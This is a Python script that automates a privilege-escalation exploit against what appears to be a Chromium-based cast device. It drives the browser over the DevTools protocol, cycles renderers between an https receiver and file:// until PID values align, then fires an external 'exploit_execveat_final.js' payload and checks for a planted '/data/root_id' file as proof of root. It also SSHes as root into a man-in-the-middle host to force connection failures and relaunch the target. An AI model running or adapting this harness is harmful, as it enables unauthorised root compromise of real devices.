#!/usr/bin/env python3
"""Optimised alignment hunter (fast cycle).

Design (from measured facts):
 - P (inner PID) and G (outer TGID) are frozen per renderer; gap only changes when a NEW
   renderer is minted. Crossing the https<->file site-isolation boundary mints one.
 - So: navigate to file:// (mints renderer, gets fresh P/G), measure, navigate back to the
   persistent https receiver (reused, cheap).
 - G attribution is by max renderer id (the freshly minted one) -> no cpuTime burn needed.
 - Expected total cycles to land gap==0 is ~pid_max = 4096 regardless of step size, so the
   only real lever is cycle time. Keep the cycle to ~3 shellouts.
"""
import subprocess, re, json, time, sys
IP='192.168.9.96'
RECV='https://cast.001060.xyz/receiver.html'
FILE='file:///data/chrome/'
FINAL='/tmp/exploit_execveat_final.js'
LOG='/tmp/opt.log'
def run(c,t=30):
    try: return subprocess.run(c,shell=True,capture_output=True,text=True,timeout=t).stdout
    except subprocess.TimeoutExpired: return ''
def say(s):
    print(s,flush=True)
    with open(LOG,'a') as f: f.write(s+'\n')
def cdp_ok(): return run("curl -s -m 2 http://%s:9222/json"%IP,3).strip().startswith('[')
def procs(n=3):
    for _ in range(n):
        out=run("timeout 10 node /tmp/getprocessinfo.mjs",11)
        try:
            j=json.loads(out.strip().splitlines()[-1])
            if j: return j
        except Exception: pass
        time.sleep(0.15)
    return None
def innerP(n=10):
    for _ in range(n):
        out=run('timeout 10 node /tmp/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"',11)
        m=re.search(r'ret=(\d+)',out)
        if m: return int(m.group(1))>>16
        time.sleep(0.1)
    return None
def nav(u): return run("timeout 15 node /tmp/lstmp.mjs '%s' >/dev/null 2>&1"%u,16)
def recover():
    say('  [recover 9222]')
    run('ssh -o BatchMode=yes -o ConnectTimeout=8 root@192.168.9.72 \'L=/home/tkiethuynh/mitm/mitm.log; n0=$(grep -c FAIL_CONN $L); touch /home/tkiethuynh/mitm/fail_conn; for i in $(seq 1 20); do sleep 2; n=$(grep -c FAIL_CONN $L); [ $((n-n0)) -ge 4 ] && break; done; sleep 2; rm -f /home/tkiethuynh/mitm/fail_conn\' >/dev/null 2>&1',80)
    run('timeout 30 python3 /tmp/cast_relaunch.py >/dev/null 2>&1',32)
    for _ in range(20):
        time.sleep(0.6)
        if cdp_ok(): return True
    return False
def proof():
    out=run("timeout 15 node /tmp/list_dir2.mjs 'file:///data/' 1200 noback",16)
    try:
        d=json.loads(out.strip().splitlines()[-1]); return [n for n in d['names'] if n=='root_id']
    except Exception: return None
def fire():
    return run('timeout 20 node /tmp/cdp_eval.mjs "$(cat %s)"'%FINAL,21).strip()[-200:]
if __name__=='__main__':
    budget=float(sys.argv[1]) if len(sys.argv)>1 else 21600
    end=time.time()+budget
    if not cdp_ok() and not recover(): say('no cdp'); sys.exit(1)
    nav(RECV)
    base=set(x['id'] for x in (procs() or []) if x['type']=='renderer')
    cyc=0; best=9999; fails=0; t0=time.time()
    while time.time()<end:
        if not cdp_ok():
            if not recover(): say('lost'); sys.exit(1)
            nav(RECV); base=set(x['id'] for x in (procs() or []) if x['type']=='renderer')
        cyc+=1
        nav(FILE)
        P=innerP()
        s=procs()
        new=[x['id'] for x in (s or []) if x['type']=='renderer' and x['id'] not in base]
        if P is None or not s or not new:
            fails+=1
            if fails%5==0: recover()
            nav(RECV); continue
        fails=0
        G=max(new)
        base=set(x['id'] for x in s if x['type']=='renderer')
        gap=(P-G)%4096
        if gap<best: best=gap
        el=time.time()-t0
        say('c%-6d P=%d G=%d gap=%d best=%d  %.1fs/cyc'%(cyc,P,G,gap,best,el/cyc))
        if gap==0:
            say('*** gap==0 -> FIRE ***')
            out=fire(); say('fire: '+str(out))
            time.sleep(6)
            if not cdp_ok(): recover()
            p=proof(); say('proof /data/root_id: '+str(p))
            json.dump({'P':P,'G':G,'fire':out,'proof':p},open('/tmp/hit.json','w'))
            sys.exit(0 if p else 3)
        nav(RECV)
    say('budget done cyc=%d best=%d'%(cyc,best))
